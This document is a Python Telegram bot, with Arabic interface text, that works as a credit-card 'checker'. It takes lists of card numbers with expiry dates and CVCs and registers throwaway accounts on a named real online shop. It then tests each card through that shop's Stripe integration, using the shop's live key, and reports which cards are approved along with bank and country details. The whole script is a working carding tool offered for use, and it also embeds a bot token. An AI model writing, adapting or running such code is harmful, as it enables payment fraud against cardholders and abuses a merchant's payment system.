
import telebot
import requests
import time
import re
import random
from io import BytesIO

TOKEN = "7724148290:AAFLGTyxjycGL4_1KAzjD9QCGu3L8Lxr2QY"
ALLOWED_USER_ID = 5617279645

bot = telebot.TeleBot(TOKEN)

def get_bin_info(bin_number):
    try:
        res = requests.get(f"https://lookup.binlist.net/{bin_number}")
        data = res.json()
        bank = data.get("bank", {}).get("name", "Unknown Bank")
        country = data.get("country", {}).get("name", "Unknown Country")
        return bank, country
    except:
        return "Unknown Bank", "Unknown Country"

def create_user_agent():
    version = random.randint(137, 140)
    return f'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{version}.0.0.0 Mobile Safari/537.36'

class PaymentGatewayProcessor:
    def __init__(self, card_string):
        self.card_data = self._parse_card_data(card_string)
        self.session = requests.Session()
        self.username = self._generate_username()

    def _parse_card_data(self, card_string):
        parts = card_string.strip().split("|")
        if len(parts) != 4:
            return None
        return {
            "card_number": parts[0],
            "exp_month": parts[1],
            "exp_year": parts[2],
            "cvc": parts[3]
        }

    def _generate_username(self):
        return ''.join(random.choices("abcdefghijklmnopqrstuvwxyz0123456789", k=10))

    def _get_nonce(self):
        try:
            r = self.session.get("https://tourshafts.com/my-account/", headers={"User-Agent": create_user_agent()})
            match = re.search(r'name="woocommerce-register-nonce" value="(.*?)"', r.text)
            return match.group(1) if match else None
        except:
            return None

    def register(self):
        nonce = self._get_nonce()
        if not nonce:
            return False
        data = {
            'email': f"{self.username}@gmail.com",
            'woocommerce-register-nonce': nonce,
            '_wp_http_referer': '/my-account/',
            'register': 'Register',
        }
        r = self.session.post("https://tourshafts.com/my-account/", data=data, headers={"User-Agent": create_user_agent()})
        return r.status_code == 200

    def get_payment_nonce(self):
        try:
            r = self.session.get("https://tourshafts.com/my-account/add-payment-method/", headers={"User-Agent": create_user_agent()})
            match = re.search(r'"add_card_nonce":"(.*?)"', r.text)
            return match.group(1) if match else None
        except:
            return None

    def create_payment_method(self):
        c = self.card_data
        data = {
            "type": "card",
            "billing_details[email]": f"{self.username}@gmail.com",
            "card[number]": c["card_number"],
            "card[cvc]": c["cvc"],
            "card[exp_month]": c["exp_month"],
            "card[exp_year]": c["exp_year"],
            "key": "pk_live_mXkZyoWtRXTA7IR4OEqX5auk00Xb8vfP3O"
        }
        headers = {
            "User-Agent": create_user_agent(),
            "Accept": "application/json",
            "origin": "https://js.stripe.com",
            "referer": "https://js.stripe.com/"
        }
        r = requests.post("https://api.stripe.com/v1/payment_methods", data=data, headers=headers)
        return r.json().get("id")

    def create_intent(self, method_id):
        nonce = self.get_payment_nonce()
        if not nonce:
            return None
        data = {
            "stripe_source_id": method_id,
            "nonce": nonce
        }
        r = self.session.post("https://tourshafts.com?wc-ajax=wc_stripe_create_setup_intent", data=data, headers={
            "User-Agent": create_user_agent(),
            "Accept": "application/json",
            "x-requested-with": "XMLHttpRequest"
        })
        return r.json()

    def run(self):
        if not self.card_data:
            return "Invalid Format"
        if not self.register():
            return "Account Registration Failed"
        pm_id = self.create_payment_method()
        if not pm_id:
            return "Payment Method Creation Failed"
        intent = self.create_intent(pm_id)
        if not intent:
            return "Setup Intent Failed"
        if intent.get("status") == "success":
            return "Approved"
        return intent.get("error", {}).get("message", "Declined")

@bot.message_handler(commands=['start'])
def welcome(message):
    if message.chat.id != ALLOWED_USER_ID:
        return
    bot.send_message(message.chat.id, "🤖 أرسل ملف كومبو أو بطاقة بصيغة:\n`4242|12|25|123`", parse_mode="Markdown")

@bot.message_handler(func=lambda m: "|" in m.text)
def check_card(message):
    if message.chat.id != ALLOWED_USER_ID:
        return
    cc = message.text.strip()
    bot.send_message(message.chat.id, f"🔍 جاري فحص: `{cc}`", parse_mode="Markdown")
    result = PaymentGatewayProcessor(cc).run()
    if "Approved" in result:
        bin_code = cc.split("|")[0][:6]
        bank, country = get_bin_info(bin_code)
        bot.send_message(message.chat.id, f"""💳 {cc}
✅ Approved
💬 {result}
🏦 البنك: {bank}
🌍 الدولة: {country}""")
    else:
        bot.send_message(message.chat.id, f"❌ {cc} — {result}")

@bot.message_handler(content_types=["document"])
def handle_file(message):
    if message.chat.id != ALLOWED_USER_ID:
        return
    file_info = bot.get_file(message.document.file_id)
    content = bot.download_file(file_info.file_path)
    cards = BytesIO(content).read().decode(errors="ignore").splitlines()
    cards = [c.strip() for c in cards if "|" in c]
    total = len(cards)
    approved = 0
    declined = 0

    status = bot.send_message(message.chat.id, f"📦 {total} بطاقة — بدء الفحص...")

    for idx, card in enumerate(cards):
        result = PaymentGatewayProcessor(card).run()
        if "Approved" in result:
            approved += 1
            bin_code = card.split("|")[0][:6]
            bank, country = get_bin_info(bin_code)
            bot.send_message(message.chat.id, f"""💳 {card}
✅ Approved
💬 {result}
🏦 البنك: {bank}
🌍 الدولة: {country}""")
        else:
            declined += 1

        try:
            bot.edit_message_text(
                chat_id=message.chat.id,
                message_id=status.message_id,
                text=f"""📊 فحص مباشر:
🔢 الإجمالي: {total}
📌 المفحوص: {idx + 1}
✅ Approved: {approved}
❌ Declined: {declined}
📍 آخر بطاقة:
`{card}`
💬 {result}""",
                parse_mode="Markdown"
            )
        except:
            pass

        time.sleep(5)

bot.polling()
